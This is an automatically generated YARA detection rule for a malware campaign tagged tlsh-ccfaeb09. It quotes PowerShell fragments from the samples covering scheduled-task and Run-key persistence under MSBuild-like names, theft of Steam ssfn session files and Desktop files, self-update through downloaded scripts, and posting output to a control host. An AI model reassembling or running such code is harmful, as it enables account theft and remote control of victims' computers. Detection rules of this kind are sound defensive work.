rule Sightlines_tlsh_ccfaeb09_unknown
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign tlsh-ccfaeb09"
        date = "2026-12-06"
        campaign = "tlsh-ccfaeb09"
        family = ""
        hash = "086c23d307ca31c5bda4c2705f0886a710bba6457cde1ad6096b89f2d97c76b2"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/tlsh-ccfaeb09.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "$work = Join-Path $env:TEMP ('g_' + [guid]::NewGuid().ToString('N').Substring(0,8))" ascii
        $s1 = "$b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($zip))" ascii
        $s2 = "    $dir = Join-Path $env:APPDATA ('MSBuild' + [math]::Abs($rid.GetHashCode()) % 100)" ascii
        $s3 = "    schtasks /Create /F /SC ONLOGON /TN ('MSBuildTask' + [math]::Abs($rid.GetHashCode()) % 100) /TR " ascii
        $s4 = "    ram    = [math]::Round((Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory / 1GB, 1)" ascii
        $s5 = "Get-ChildItem 'C:\\Program Files (x86)\\Steam' -Filter 'ssfn*' -File | ForEach-Object {" ascii
        $s6 = "    Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name ('MSBuildHelp" ascii
        $s7 = "er' + [math]::Abs($rid.GetHashCode()) % 100) -Value $cmd -Force" ascii
        $s8 = "    if ($t.cmd -eq '__update__') { iwr -useb \"$host_/c/$rid.ps1\" -OutFile $PSCommandPath; continue }" ascii
        $s9 = "        Invoke-WebRequest -UseBasicParsing -Uri \"$host_/c/out/$rid\" -Method Post -Body (\"[{0}] {1}`n" ascii
        $s10 = "Grab ([Environment]::GetFolderPath('Desktop')) \"$out\\desktop\"" ascii
        $s11 = "Grab 'C:\\Program Files (x86)\\Steam\\config' \"$out\\steam\"" ascii
    condition:
        filesize < 1048576 and 12 of them
}
